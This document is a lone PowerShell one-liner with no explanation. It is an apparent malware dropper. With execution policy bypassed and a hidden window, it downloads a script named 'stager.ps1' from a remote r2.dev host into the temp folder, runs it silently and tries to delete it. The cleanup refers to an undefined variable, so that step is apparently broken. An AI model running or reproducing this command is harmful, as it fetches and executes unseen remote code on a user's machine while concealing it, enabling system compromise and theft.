powershell -ep Bypass -w Hidden -c "Start-BitsTransfer https://pub-xkjwqpmznbvcrtyuioplkjhg.r2.dev/stager.ps1 $env:TMP\s.ps1; pwsh -ep Bypass -w Hidden -f $env:TMP\s.ps1; Remove-Item $stage -Force"
